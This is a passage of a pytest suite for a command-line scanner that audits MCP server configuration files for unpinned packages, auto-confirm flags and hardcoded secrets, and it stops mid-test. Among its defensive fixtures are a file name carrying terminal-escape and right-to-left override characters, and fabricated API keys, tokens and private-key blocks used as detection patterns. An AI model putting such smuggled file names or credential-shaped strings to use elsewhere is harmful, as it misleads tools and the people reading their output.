"""`mcpwarden-gate scan`, written from docs/SPEC-scan.md (sections 1-7) only.

Black-box. Most tests call `mcpwarden_gate.__main__.main(["scan", ...])` with capsys; exit codes, hostile
files that could hang (FIFO, huge sparse file) and the defaults (`--home`/`--root` omitted) run in a
subprocess (`python -m mcpwarden_gate scan`). Every in-process test sets `--home` and `--root` to directories
under tmp_path, so nothing real is read. The one deliberate exception is the parent-directory walk of
`.mcp.json` when `--root` is NOT below `--home` (the spec says: up to the filesystem root); there the
real ancestors of tmp_path are read too, which is only a risk if one of them holds a `.mcp.json`.

The spec leaves some points open (exact wording of titles, option parsing in docker command lines,
whether a version prefix like `1.2` is exact, ...). Tests never force one reading: they accept
alternatives, or are marked xfail(strict=False, reason="spec unclear: ...").
"""

from __future__ import annotations

import hashlib
import json
import os
import re
import socket
import stat
import subprocess
import sys
import unicodedata
from pathlib import Path
from types import SimpleNamespace

import pytest

from mcpwarden_gate.__main__ import main
from mcpwarden_gate.config import Policy

ROOT = Path(__file__).resolve().parents[1]
SRC = ROOT / "src"
import site as _site
_USP = _site.getusersitepackages() if hasattr(_site, "getusersitepackages") else ""
_PYTHONPATH_EXTRA = ([_USP] if isinstance(_USP, str) else _USP) if _USP else []
LEVELS = ["critical", "high", "medium", "low", "info"]
RANK = {lv: len(LEVELS) - i for i, lv in enumerate(LEVELS)}
HEX64 = "0123456789abcdef" * 4
DIGEST = "sha256:" + HEX64
PLACEHOLDER = "__SET_AT_RUNTIME__"


def unclear(why: str):
    return pytest.mark.xfail(strict=False, reason="spec unclear: " + why)


# --------------------------------------------------------------------------- harness
class Res:
    def __init__(self, rc, out, err):
        self.rc, self.out, self.err = rc, out, err

    @property
    def both(self):
        return self.out + "\n" + self.err


def run(capsys, argv) -> Res:
    capsys.readouterr()
    try:
        rc = main(argv)
    except SystemExit as exc:          # argparse errors
        code = exc.code
        rc = code if isinstance(code, int) else (0 if code is None else 2)
    cap = capsys.readouterr()
    return Res(rc, cap.out, cap.err)


@pytest.fixture
def ws(tmp_path):
    home = tmp_path / "home"
    root = home / "proj"
    root.mkdir(parents=True)
    return SimpleNamespace(tmp=tmp_path, home=home, root=root)


def base(ws):
    return ["scan", "--home", str(ws.home), "--root", str(ws.root)]


def scan(capsys, ws, *extra, fmt="json", fail_on="never") -> Res:
    argv = base(ws)
    if fmt:
        argv += ["--format", fmt]
    if fail_on:
        argv += ["--fail-on", fail_on]
    return run(capsys, argv + [str(e) for e in extra])


def _no_const(name):
    raise ValueError("non-standard JSON constant in output: " + name)


def loadj(text):
    return json.loads(text, parse_constant=_no_const)


def jscan(capsys, ws, *extra, fail_on="never"):
    r = scan(capsys, ws, *extra, fmt="json", fail_on=fail_on)
    return r, loadj(r.out)


def write_json(path: Path, obj) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(obj), encoding="utf-8")
    return path


def write_raw(path: Path, data) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data if isinstance(data, bytes) else data.encode("utf-8"))
    return path


def S(cmd, *args, **kw):
    d = {"command": cmd}
    if args:
        d["args"] = list(args)
    d.update(kw)
    return d


def R(url, **kw):
    return {"url": url, **kw}


def mcp(ws, servers, key="mcpServers"):
    return write_json(ws.root / ".mcp.json", {key: servers})


def findings_for(capsys, ws, entry, name="srv", **kw):
    mcp(ws, {name: entry})
    r, data = jscan(capsys, ws, **kw)
    return [f for f in data["findings"] if f["server"] == name]


def ids(fs):
    return {f["id"] for f in fs}


def sevs(fs, fid):
    return {f["severity"] for f in fs if f["id"] == fid}


def all_findings(capsys, ws, *extra):
    r, data = jscan(capsys, ws, *extra)
    return data["findings"]


def bad_chars(text, allow="\n\t"):
    return sorted({c for c in text if c not in allow
                   and unicodedata.category(c) in {"Cc", "Cf", "Cs", "Co", "Cn", "Zl", "Zp"}})


def sp(args, cwd=None, home=None, timeout=60, extra_env=None):
    _pp = os.pathsep.join([str(SRC)] + _PYTHONPATH_EXTRA)
    env = {**os.environ, "PYTHONPATH": _pp, "PYTHONIOENCODING": "utf-8"}
    if home is not None:
        env["HOME"] = str(home)
        env["USERPROFILE"] = str(home)
    env.update(extra_env or {})
    p = subprocess.run([sys.executable, "-m", "mcpwarden_gate", *[str(a) for a in args]],
                       capture_output=True, cwd=str(cwd) if cwd else None, env=env, timeout=timeout)
    return Res(p.returncode, p.stdout.decode("utf-8", "replace"), p.stderr.decode("utf-8", "replace"))


def sp_scan(ws, *extra, fmt="json", fail_on="never", **kw):
    args = ["scan", "--home", ws.home, "--root", ws.root]
    if fmt:
        args += ["--format", fmt]
    if fail_on:
        args += ["--fail-on", fail_on]
    return sp(args + list(extra), cwd=ws.tmp, home=ws.home, **kw)


def write_policy(path: Path, servers: dict, profiles: dict, tools: dict | None = None) -> Path:
    """servers: name -> command list; profiles: name -> allow list; tools: name -> [tool names]."""
    lines = ['[gateway]', 'owner = ""', 'egress_allow = []', 'initial_labels = ["D"]', ""]
    for name, cmd in servers.items():
        lines += [f"[servers.{name}]", f"command = {json.dumps(cmd)}", 'trust = "third_party"', ""]
        for t in (tools or {}).get(name, []):
            lines += [f"[servers.{name}.tools.{t}]", 'effect = "none"', ""]
    for pname, allow in profiles.items():
        lines += [f"[profiles.{pname}]", f"allow = {json.dumps(allow)}", ""]
    path.write_text("\n".join(lines), encoding="utf-8")
    return path


def tree_state(*dirs: Path):
    state = {}
    for d in dirs:
        for p in sorted(d.rglob("*")):
            try:
                if p.is_symlink():
                    state[str(p)] = ("link", os.readlink(p))
                elif p.is_file():
                    state[str(p)] = ("file", hashlib.sha256(p.read_bytes()).hexdigest(), p.stat().st_mode)
                else:
                    state[str(p)] = ("other", stat.S_IFMT(p.lstat().st_mode))
            except OSError:
                state[str(p)] = ("err",)
    return state


# =========================================================================== 1. CLI basics
def test_help_lists_scan_options():
    r = sp(["scan", "--help"])
    assert r.rc == 0
    for opt in ("--root", "--home", "--path", "--client", "--format", "--out", "--fail-on",
                "--policy", "--suggest-policy", "--force", "--run"):
        assert opt in r.out


def test_no_config_found_is_empty_valid_json(ws, capsys):
    r, data = jscan(capsys, ws, fail_on="high")
    assert r.rc == 0
    assert r.err.strip(), "a hint on stderr is required"
    assert data["scan_version"] == 1
    assert data["configs"] == [] and data["findings"] == [] and data["servers"] == []
    s = data["summary"]
    for k in LEVELS + ["configs", "servers", "unchecked"]:
        assert s[k] == 0


def test_no_config_found_is_empty_valid_sarif(ws, capsys):
    r = scan(capsys, ws, fmt="sarif", fail_on="high")
    assert r.rc == 0 and r.err.strip()
    doc = loadj(r.out)
    assert doc["version"] == "2.1.0"
    assert len(doc["runs"]) == 1
    assert doc["runs"][0]["results"] == []


def test_no_config_found_text_exit_zero(ws, capsys):
    r = scan(capsys, ws, fmt="text", fail_on="high")
    assert r.rc == 0 and r.err.strip()


@pytest.mark.parametrize("argv", [
    ["--format", "xml"], ["--fail-on", "urgent"], ["--client", "emacs"], ["--bogus-flag"],
])
def test_bad_options_exit_2(argv, ws, capsys):
    r = run(capsys, base(ws) + argv)
    assert r.rc == 2


def test_path_missing_exit_2(ws, capsys):
    r = run(capsys, base(ws) + ["--path", str(ws.tmp / "nope.json"), "--format", "json"])
    assert r.rc == 2
    assert "Traceback" not in r.both


def test_path_missing_among_good_paths_exit_2(ws, capsys):
    good = write_json(ws.tmp / "ok.json", {"mcpServers": {}})
    r = run(capsys, base(ws) + ["--path", str(good), "--path", str(ws.tmp / "nope.json")])
    assert r.rc == 2


@pytest.mark.skipif(os.name != "posix" or (hasattr(os, "geteuid") and os.geteuid() == 0), reason="needs non-root posix")
def test_path_unreadable_exit_2(ws, capsys):
    f = write_json(ws.tmp / "locked.json", {"mcpServers": {}})
    f.chmod(0)
    try:
        r = run(capsys, base(ws) + ["--path", str(f)])
    finally:
        f.chmod(0o600)
    assert r.rc == 2


def test_path_directory_exit_2(ws, capsys):
    d = ws.tmp / "adir"
    d.mkdir()
    r = run(capsys, base(ws) + ["--path", str(d)])
    assert r.rc == 2 and "Traceback" not in r.both


@unclear("whether a hostile explicit path name is escaped in error messages")
def test_path_error_message_has_no_raw_control_chars(ws, capsys):
    r = run(capsys, base(ws) + ["--path", str(ws.tmp / "x\x1b[31m\u202eevil.json")])
    assert r.rc == 2
    assert bad_chars(r.both) == []


def test_run_flag_exit_2_and_message(ws, capsys):
    r = run(capsys, base(ws) + ["--run"])
    assert r.rc == 2
    assert "--run is not implemented yet" in r.both


def test_run_flag_exit_2_with_configs_present(ws, capsys):
    mcp(ws, {"a": S("npx", "pkg")})
    r = run(capsys, base(ws) + ["--run", "--format", "json"])
    assert r.rc == 2
    assert "--run is not implemented yet" in r.both


def test_run_starts_nothing_subprocess_marker(ws):
    marker = ws.tmp / "MARKER"
    mcp(ws, {"a": S("sh", "-c", f"touch {marker}"), "b": S("touch", str(marker))})
    r = sp_scan(ws, "--run", fail_on="never")
    assert r.rc == 2
    assert not marker.exists()


def test_run_starts_nothing_patched(ws, capsys, monkeypatch):
    calls = _patch_everything(monkeypatch)
    mcp(ws, {"a": S("sh", "-c", "true"), "r": R("http://example.com/x")})
    r = run(capsys, base(ws) + ["--run"])
    assert r.rc == 2
    assert calls == []


# =========================================================================== 2. search paths
SOURCES = [
    # (id, base, relative path, key, client)
    ("desktop-mac", "home", "Library/Application Support/Claude/claude_desktop_config.json", "mcpServers", "claude-desktop"),
    ("desktop-linux", "home", ".config/Claude/claude_desktop_config.json", "mcpServers", "claude-desktop"),
    ("desktop-win", "home", "AppData/Roaming/Claude/claude_desktop_config.json", "mcpServers", "claude-desktop"),
    ("code-root", "root", ".mcp.json", "mcpServers", "claude-code"),
    ("code-home-claude-json", "home", ".claude.json", "mcpServers", "claude-code"),
    ("cursor-home", "home", ".cursor/mcp.json", "mcpServers", "cursor"),
    ("cursor-root", "root", ".cursor/mcp.json", "mcpServers", "cursor"),
    ("vscode-root", "root", ".vscode/mcp.json", "servers", "vscode"),
    ("vscode-mac", "home", "Library/Application Support/Code/User/mcp.json", "servers", "vscode"),
    ("vscode-linux", "home", ".config/Code/User/mcp.json", "servers", "vscode"),
]


@pytest.mark.parametrize("base_name,rel,key,client", [s[1:] for s in SOURCES], ids=[s[0] for s in SOURCES])
def test_search_path_found_with_client(base_name, rel, key, client, ws, capsys):
    target = getattr(ws, base_name) / rel
    write_json(target, {key: {"found": S("npx", "pkg")}})
    r, data = jscan(capsys, ws)
    fs = [f for f in data["findings"] if f["server"] == "found"]
    assert "P001" in ids(fs), data
    assert all(f["client"] == client for f in fs)
    assert all(str(f["config"]).endswith(rel) for f in fs)
    assert any(c["client"] == client and str(c["path"]).endswith(rel) and c["status"] == "ok" and c["servers"] == 1
               for c in data["configs"])


@pytest.mark.parametrize("base_name,rel,key,client", [s[1:] for s in SOURCES], ids=[s[0] for s in SOURCES])
def test_search_client_filter_excludes_other_clients(base_name, rel, key, client, ws, capsys):
    target = getattr(ws, base_name) / rel
    write_json(target, {key: {"found": S("npx", "pkg")}})
    other = next(c for c in ("cursor", "vscode", "claude-desktop") if c != client)
    r, data = jscan(capsys, ws, "--client", other)
    assert data["findings"] == []
    r, data = jscan(capsys, ws, "--client", client)
    assert "P001" in ids(data["findings"])


def test_search_client_filter_multiple(ws, capsys):
    write_json(ws.root / ".mcp.json", {"mcpServers": {"code": S("npx", "pkg")}})
    write_json(ws.home / ".cursor/mcp.json", {"mcpServers": {"cur": S("npx", "pkg")}})
    write_json(ws.root / ".vscode/mcp.json", {"servers": {"vs": S("npx", "pkg")}})
    r, data = jscan(capsys, ws, "--client", "cursor", "--client", "vscode")
    assert {f["server"] for f in data["findings"]} == {"cur", "vs"}
    r, data = jscan(capsys, ws)
    assert {f["server"] for f in data["findings"]} == {"code", "cur", "vs"}


def test_search_claude_json_projects_key_for_root(ws, capsys):
    write_json(ws.home / ".claude.json", {
        "mcpServers": {"top": S("npx", "pkg")},
        "projects": {str(ws.root): {"mcpServers": {"proj": S("npx", "pkg")}}}})
    r, data = jscan(capsys, ws)
    names = {f["server"] for f in data["findings"]}
    assert {"top", "proj"} <= names
    assert all(f["client"] == "claude-code" for f in data["findings"] if f["server"] in ("top", "proj"))


def test_search_claude_json_other_projects_never_crash(ws, capsys):
    write_json(ws.home / ".claude.json", {
        "projects": {"/somewhere/else": {"mcpServers": {"x": S("npx", "pkg")}}, "/p2": "not-an-object", "/p3": {}}})
    r, data = jscan(capsys, ws)
    assert r.rc in (0, 1) and isinstance(data["findings"], list)


def test_search_parent_dirs_up_to_home(ws, capsys):
    deep = ws.home / "a" / "b" / "proj"
    deep.mkdir(parents=True)
    write_json(deep / ".mcp.json", {"mcpServers": {"s_proj": S("npx", "pkg")}})
    write_json(deep.parent / ".mcp.json", {"mcpServers": {"s_b": S("npx", "pkg")}})
    write_json(deep.parent.parent / ".mcp.json", {"mcpServers": {"s_a": S("npx", "pkg")}})
    r = run(capsys, ["scan", "--home", str(ws.home), "--root", str(deep), "--format", "json", "--fail-on", "never"])
    data = loadj(r.out)
    assert {"s_proj", "s_b", "s_a"} <= {f["server"] for f in data["findings"]}


def test_search_parent_walk_stops_at_home(ws, capsys):
    write_json(ws.tmp / ".mcp.json", {"mcpServers": {"above_home": S("npx", "pkg")}})
    r, data = jscan(capsys, ws)
    assert "above_home" not in {f["server"] for f in data["findings"]}


@unclear("whether <home>/.mcp.json itself counts as 'Home-Wurzel' and is read")
def test_search_parent_walk_includes_home_itself(ws, capsys):
    write_json(ws.home / ".mcp.json", {"mcpServers": {"at_home": S("npx", "pkg")}})
    r, data = jscan(capsys, ws)
    assert "at_home" in {f["server"] for f in data["findings"]}


def test_search_parent_walk_to_filesystem_root_when_root_not_under_home(tmp_path, capsys):
    home = tmp_path / "home"
    home.mkdir()
    deep = tmp_path / "ws" / "x" / "proj"
    deep.mkdir(parents=True)
    write_json(tmp_path / "ws" / ".mcp.json", {"mcpServers": {"outer": S("npx", "pkg")}})
    write_json(tmp_path / ".mcp.json", {"mcpServers": {"outermost": S("npx", "pkg")}})
    r = run(capsys, ["scan", "--home", str(home), "--root", str(deep), "--format", "json", "--fail-on", "never"])
    names = {f["server"] for f in loadj(r.out)["findings"]}
    assert {"outer", "outermost"} <= names


def test_search_wrong_server_key_ignored(ws, capsys):
    write_json(ws.home / ".cursor/mcp.json", {"servers": {"x": S("npx", "pkg")}})
    r, data = jscan(capsys, ws)
    assert "x" not in {f["server"] for f in data["findings"]}


def test_search_vscode_uses_servers_key_not_mcpservers(ws, capsys):
    write_json(ws.root / ".vscode/mcp.json", {"mcpServers": {"x": S("npx", "pkg")}})
    r, data = jscan(capsys, ws)
    assert "x" not in {f["server"] for f in data["findings"]}


def test_search_no_auto_search_with_path(ws, capsys):
    mcp(ws, {"auto": S("npx", "pkg")})
    only = write_json(ws.tmp / "only.json", {"mcpServers": {"explicit": S("npx", "pkg")}})
    r, data = jscan(capsys, ws, "--path", only)
    names = {f["server"] for f in data["findings"]}
    assert "explicit" in names and "auto" not in names
    assert len(data["configs"]) == 1


def test_path_repeatable(ws, capsys):
    a = write_json(ws.tmp / "a.json", {"mcpServers": {"sa": S("npx", "pkg")}})
    b = write_json(ws.tmp / "b.json", {"mcpServers": {"sb": S("npx", "pkg")}})
    r, data = jscan(capsys, ws, "--path", a, "--path", b)
    assert {"sa", "sb"} <= {f["server"] for f in data["findings"]}
    assert len(data["configs"]) == 2


@pytest.mark.parametrize("fname,client", [
    ("claude_desktop_config.json", "claude-desktop"),
    (".mcp.json", "claude-code"),
    (".claude.json", "claude-code"),
    ("whatever.json", "generic"),
])
def test_path_client_guessed_from_filename(fname, client, ws, capsys):
    p = write_json(ws.tmp / "d" / fname, {"mcpServers": {"s": S("npx", "pkg")}})
    r, data = jscan(capsys, ws, "--path", p)
    assert data["findings"], data
    assert {f["client"] for f in data["findings"]} == {client}


def test_symlinked_config_is_read_and_reports_link_path(ws, capsys):
    real = write_json(ws.tmp / "elsewhere" / "real-config.json", {"mcpServers": {"s": S("npx", "pkg")}})
    (ws.root / ".mcp.json").symlink_to(real)
    r, data = jscan(capsys, ws)
    fs = [f for f in data["findings"] if f["server"] == "s"]
    assert fs
    assert all(f["config"].endswith(".mcp.json") and "real-config" not in f["config"] for f in fs)


def test_directory_named_like_config_does_not_crash(ws, capsys):
    (ws.root / ".mcp.json").mkdir()
    r, data = jscan(capsys, ws)
    assert r.rc in (0, 1)
    assert "Traceback" not in r.err


def test_same_server_in_two_configs_gets_own_findings(ws, capsys):
    write_json(ws.root / ".mcp.json", {"mcpServers": {"dup": S("npx", "pkg")}})
    write_json(ws.home / ".cursor/mcp.json", {"mcpServers": {"dup": S("npx", "pkg")}})
    r, data = jscan(capsys, ws)
    p001 = [f for f in data["findings"] if f["id"] == "P001" and f["server"] == "dup"]
    assert len({f["config"] for f in p001}) == 2


# =========================================================================== 3. JSONC / dialect
def test_jsonc_line_and_block_comments_and_trailing_commas(ws, capsys):
    write_raw(ws.root / ".vscode/mcp.json", """{
      // a line comment with "quotes" and a trailing comma below
      "servers": {
        /* block
           comment */
        "j": {"command": "npx", "args": ["pkg",],}, // trailing
      },
    }""")
    r, data = jscan(capsys, ws)
    assert "P001" in ids([f for f in data["findings"] if f["server"] == "j"])
    assert all(c["status"] == "ok" for c in data["configs"])
    assert not [f for f in data["findings"] if f["id"] == "S001"]


def test_jsonc_comment_markers_inside_strings_are_kept(ws, capsys):
    write_raw(ws.root / ".mcp.json", json.dumps({"mcpServers": {"j": S(
        "node", "server.js", "//not-a-comment", "/* nor this */", "--url=https://example.org/a//b")}}))
    r, data = jscan(capsys, ws)
    srv = [s for s in data["servers"] if s["name"] == "j"][0]
    assert "//not-a-comment" in srv["command"]
    assert "/* nor this */" in srv["command"]
    assert "--url=https://example.org/a//b" in srv["command"]


@pytest.mark.parametrize("raw", [
    "{mcpServers: {}}",                       # unquoted keys
    "{'mcpServers': {}}",                     # single quotes
    '{"mcpServers": {}} # hash comment',      # hash comments
    '{"mcpServers": {} /* never closed }',    # unterminated block comment
    '{"mcpServers": {"a": {"command": "x"}}',  # truncated
    "",                                       # empty
    "not json at all",
    "[1, 2, 3]",                              # top level not an object
], ids=["unquoted", "single-quote", "hash", "open-comment", "truncated", "empty", "text", "array"])
def test_other_dialects_and_garbage_are_s001(raw, ws, capsys):
    write_raw(ws.root / ".mcp.json", raw)
    r, data = jscan(capsys, ws)
    s001 = [f for f in data["findings"] if f["id"] == "S001"]
    assert s001, data
    assert all(f["severity"] == "high" for f in s001)     # review finding 3: an unchecked file must fail the default gate
    assert data["summary"]["unchecked"] >= 1
    assert any(c["status"] != "ok" for c in data["configs"])


# =========================================================================== P001
P001_POS = {
    "npx-bare": S("npx", "some-pkg"),
    "npx-latest": S("npx", "some-pkg@latest"),
    "npx-next": S("npx", "some-pkg@next"),
    "npx-tag": S("npx", "some-pkg@beta"),
    "npx-caret": S("npx", "some-pkg@^1.2.0"),
    "npx-tilde": S("npx", "some-pkg@~1.2.0"),
    "npx-gte": S("npx", "some-pkg@>=1.0.0"),
    "npx-star": S("npx", "some-pkg@*"),
    "npx-x": S("npx", "some-pkg@1.x"),
    "npx-scoped-bare": S("npx", "@scope/some-pkg"),
    "npx-scoped-latest": S("npx", "@scope/some-pkg@latest"),
    "npx-y-bare": S("npx", "-y", "some-pkg"),
    "bunx-bare": S("bunx", "some-pkg"),
    "pnpm-dlx": S("pnpm", "dlx", "some-pkg"),
    "yarn-dlx": S("yarn", "dlx", "some-pkg"),
    "uvx-bare": S("uvx", "some-pkg"),
    "uvx-range": S("uvx", "some-pkg>=1.0"),
    "uvx-latest": S("uvx", "some-pkg@latest"),
    "pipx-run": S("pipx", "run", "some-pkg"),
    "uv-tool-run": S("uv", "tool", "run", "some-pkg"),
    "deno-url": S("deno", "run", "https://example.org/mod.ts"),
    "deno-url-flags": S("deno", "run", "--allow-net", "https://example.org/mod.ts"),
    "win-cmd": S("C:\\tools\\npx.cmd", "some-pkg"),
    "win-exe": S("npx.exe", "some-pkg"),
    "win-bat-fwd": S("C:/tools/npx.bat", "some-pkg"),
    "win-spaces": S("C:\\Program Files\\nodejs\\npx.cmd", "some-pkg"),
    "abs-path": S("/usr/local/bin/npx", "some-pkg"),
    "env-prefix": S("env", "FOO=1", "npx", "some-pkg"),
    "env-two-vars": S("env", "FOO=1", "BAR=2", "npx", "some-pkg"),
    "sudo-prefix": S("sudo", "npx", "some-pkg"),
    "doas-prefix": S("doas", "npx", "some-pkg"),
    "sudo-env": S("sudo", "env", "FOO=1", "npx", "some-pkg"),
}


@pytest.mark.parametrize("entry", list(P001_POS.values()), ids=list(P001_POS))
def test_p001_positive(entry, ws, capsys):
    fs = findings_for(capsys, ws, entry)
    p = [f for f in fs if f["id"] == "P001"]
    assert p, fs
    assert sevs(fs, "P001") == {"high"}
    assert all(f["evidence"] for f in p)


P001_NEG = {
    "npx-exact": S("npx", "some-pkg@1.2.3"),
    "npx-y-exact": S("npx", "-y", "some-pkg@1.2.3"),
    "npx-yes-exact": S("npx", "--yes", "some-pkg@1.2.3"),
    "npx-scoped-exact": S("npx", "@scope/some-pkg@1.2.3"),
    "bunx-exact": S("bunx", "some-pkg@1.2.3"),
    "pnpm-dlx-exact": S("pnpm", "dlx", "some-pkg@1.2.3"),
    "yarn-dlx-exact": S("yarn", "dlx", "some-pkg@1.2.3"),
    "uvx-eq": S("uvx", "some-pkg==1.2.3"),
    "uvx-at": S("uvx", "some-pkg@1.2.3"),
    "pipx-eq": S("pipx", "run", "some-pkg==1.2.3"),
    "pipx-at": S("pipx", "run", "some-pkg@1.2.3"),
    "uv-tool-run-eq": S("uv", "tool", "run", "some-pkg==1.2.3"),
    "deno-local": S("deno", "run", "server.ts"),
    "node": S("node", "server.js"),
    "python-module": S("python3", "-m", "some_module"),
    "docker-digest": S("docker", "run", "-i", "--rm", "img@" + DIGEST),
    "docker-tag-and-digest": S("docker", "run", "-i", "--rm", "reg.example/img:1.2.3@" + DIGEST),
    "podman-digest": S("podman", "run", "-i", "--rm", "img@" + DIGEST),
    "mcpwarden-gate": S("mcpwarden-gate", "run", "--policy", "gateway.toml"),
    "win-exact": S("C:\\tools\\npx.cmd", "some-pkg@1.2.3"),
    "env-exact": S("env", "FOO=1", "npx", "some-pkg@1.2.3"),
    "sudo-exact": S("sudo", "npx", "some-pkg@1.2.3"),
}


@pytest.mark.parametrize("entry", list(P001_NEG.values()), ids=list(P001_NEG))
def test_p001_negative(entry, ws, capsys):
    fs = findings_for(capsys, ws, entry)
    assert "P001" not in ids(fs), fs


@unclear("whether a deno URL with @version is 'fixed'")
def test_p001_deno_versioned_url_is_fixed(ws, capsys):
    fs = findings_for(capsys, ws, S("deno", "run", "https://deno.land/x/some@1.2.3/mod.ts"))
    assert "P001" not in ids(fs)


@unclear("whether a partial version such as 1.2 is a range")
def test_p001_partial_version_is_not_exact(ws, capsys):
    fs = findings_for(capsys, ws, S("npx", "some-pkg@1.2"))
    assert "P001" in ids(fs)


DOCKER_CASES = [
    ("untagged", "img", "high"),
    ("latest", "img:latest", "high"),
    ("registry-latest", "ghcr.io/org/img:latest", "high"),
    ("tag-version", "img:1.2", "medium"),
    ("tag-exact", "img:1.2.3", "medium"),
    ("registry-tag", "ghcr.io/org/img:1.2.3", "medium"),
    ("registry-port-untagged", "localhost:5000/img", "high"),
    ("registry-port-tagged", "localhost:5000/img:1.2", "medium"),
    ("digest", "img@" + DIGEST, None),
    ("tag-digest", "img:1.2.3@" + DIGEST, None),
    ("registry-digest", "ghcr.io/org/img@" + DIGEST, None),
]


@pytest.mark.parametrize("prog", ["docker", "podman"])
@pytest.mark.parametrize("image,expected", [c[1:] for c in DOCKER_CASES], ids=[c[0] for c in DOCKER_CASES])
def test_p001_docker_severities(prog, image, expected, ws, capsys):
    fs = findings_for(capsys, ws, S(prog, "run", "-i", "--rm", image))
    if expected is None:
        assert "P001" not in ids(fs), fs
    else:
        assert sevs(fs, "P001") == {expected}, fs


@unclear("how option values before IMAGE (e.g. -e NAME) are parsed")
def test_p001_docker_option_values_before_image(ws, capsys):
    fs = findings_for(capsys, ws, S("docker", "run", "-i", "--rm", "-e", "SOME_VAR", "img@" + DIGEST))
    assert "P001" not in ids(fs)


# =========================================================================== P002
@pytest.mark.parametrize("entry", [
    S("npx", "-y", "some-pkg@1.2.3"),
    S("npx", "--yes", "some-pkg@1.2.3"),
    S("npx", "-y", "some-pkg"),
    S("npx", "--yes", "some-pkg@latest"),
    S("C:\\x\\npx.cmd", "-y", "some-pkg@1.2.3"),
    S("env", "FOO=1", "npx", "-y", "some-pkg@1.2.3"),
], ids=["y-exact", "yes-exact", "y-bare", "yes-latest", "win", "env"])
def test_p002_positive(entry, ws, capsys):
    fs = findings_for(capsys, ws, entry)
    assert sevs(fs, "P002") == {"medium"}, fs


@pytest.mark.parametrize("entry", [
    S("npx", "some-pkg@1.2.3"),
    S("uvx", "some-pkg==1.2.3"),
    S("uvx", "some-pkg"),
    S("node", "server.js", "-y"),
    S("docker", "run", "-i", "--rm", "img@" + DIGEST),
], ids=["npx-no-y", "uvx-exact", "uvx-bare", "node", "docker"])
def test_p002_negative(entry, ws, capsys):
    assert "P002" not in ids(findings_for(capsys, ws, entry))


def test_p002_y_with_exact_version_has_no_p001(ws, capsys):
    fs = findings_for(capsys, ws, S("npx", "-y", "some-pkg@1.2.3"))
    assert "P002" in ids(fs) and "P001" not in ids(fs)


def test_p002_uvx_without_version_stays_p001_only(ws, capsys):
    fs = findings_for(capsys, ws, S("uvx", "some-pkg"))
    assert "P001" in ids(fs) and "P002" not in ids(fs)


@unclear("'pnpm dlx ohne Rueckfrage' does not say which flag pnpm dlx needs")
def test_p002_pnpm_dlx(ws, capsys):
    fs = findings_for(capsys, ws, S("pnpm", "dlx", "some-pkg@1.2.3"))
    assert "P002" in ids(fs)


# =========================================================================== P003
SECRET = "Vb8Nm3Kd7Qz2"
NODE = lambda **kw: S("node", "server.js", **kw)  # noqa: E731


@pytest.mark.parametrize("key", ["API_KEY", "my_token", "SECRET", "DB_PASSWD", "PWD_VALUE", "CREDENTIALS",
                                 "AUTH_HEADER", "BEARER", "password", "GitHubToken"])
def test_p003_env_key_name_positive(key, ws, capsys):
    fs = findings_for(capsys, ws, NODE(env={key: SECRET}))
    assert sevs(fs, "P003") == {"high"}, fs
    assert any(key in json.dumps(f) for f in fs if f["id"] == "P003"), "finding names the key"


@pytest.mark.parametrize("key,value", [
    ("LOG_LEVEL", "debug"), ("PATH", "/usr/bin"), ("HOME", "/home/x"), ("NODE_ENV", "production"), ("PORT", "8080"),
    ("API_KEY", ""), ("API_KEY", "${API_KEY}"), ("API_KEY", "$API_KEY"), ("API_KEY", "${env:API_KEY}"),
    ("API_KEY", "${input:api-key}"), ("API_KEY", "<your-key-here>"), ("API_KEY", "env:API_KEY"),
    ("PASSWORD", "${DB_PASSWORD}"),
], ids=lambda v: str(v)[:20] or "empty")
def test_p003_env_negative(key, value, ws, capsys):
    fs = findings_for(capsys, ws, NODE(env={key: value}))
    assert "P003" not in ids(fs), fs


def test_p003_env_evidence_is_redacted_with_length(ws, capsys):
    fs = findings_for(capsys, ws, NODE(env={"DB_PASSWORD": SECRET}))
    p = [f for f in fs if f["id"] == "P003"]
    assert p
    found = [re.search(r"value redacted \((\d+) chars\)", f["evidence"] or "") for f in p]
    assert any(m and int(m.group(1)) == len(SECRET) for m in found), [f["evidence"] for f in p]


VAL_PATTERNS = {
    "sk": "sk-" + "Zq7vK2mXp9RtB4nLw8Yd3HcJ",
    "ghp": "ghp_" + "Q3wE8rT1yU6iO0pA4sD9fG2hJ7kL5zXc",
    "gho": "gho_" + "Mn7Bv3Cx9Zl5Kj1Hg8Fd4Sa2Pq6Wo0Ie",
    "github_pat": "github_pat_" + "11ABCDEFG0xZ7Q3M9X2L5V8N4R1_Lm2Vb5Nc8Xz3Qw7Er4Ty",
    "slack-b": "xoxb-" + "5839201746-1957384620-Qw3Er8Ty5Ui2Op7AsDf9Gh1J",
    "slack-p": "xoxp-" + "5839201746-1957384620-Qw3Er8Ty5Ui2Op7AsDf9Gh1J",
    "akia": "AKIA" + "Z7Q3M9X2L5V8N4R1",
    "aiza": "AIza" + "SyB3x9Lm2Qv7Rt5Zc1Wd8Nf4Hj6Kp0GsUe",
    "jwt": "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ4OTdRcjIifQ.Sig7nAtUr3Xq9Lm2Vb5NcKd",
    "pem": "-----BEGIN PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0BAQEF9Xq3Lm7Vn5RtB2\n-----END PRIVATE KEY-----",
    "rsa-pem": "-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA9Xq3Lm7Vn5RtB2\n-----END RSA PRIVATE KEY-----",
}


@pytest.mark.parametrize("value", list(VAL_PATTERNS.values()), ids=list(VAL_PATTERNS))
def test_p003_value_pattern_in_env_with_neutral_name(value, ws, capsys):
    fs = findings_for(capsys, ws, NODE(env={"SOME_SETTING": value}))
    assert sevs(fs, "P003") == {"high"}, fs


@pytest.mark.parametrize("value", list(VAL_PATTERNS.values()), ids=list(VAL_PATTERNS))
def test_p003_value_pattern_in_args(value, ws, capsys):
    fs = findings_for(capsys, ws, S("node", "server.js", "--config", value))
    assert "P003" in ids(fs), fs


def test_p003_url_credentials_in_args(ws, capsys):
    fs = findings_for(capsys, ws, S("node", "server.js", "--endpoint", "https://svc:Zp9Xq3Lm7Vn5RtB2@host.example/x"))
    assert "P003" in ids(fs)


def test_p003_url_credentials_in_remote_url(ws, capsys):
    fs = findings_for(capsys, ws, R("https://svc:Zp9Xq3Lm7Vn5RtB2@host.example/x"))
    assert "P003" in ids(fs)


@pytest.mark.parametrize("value", [
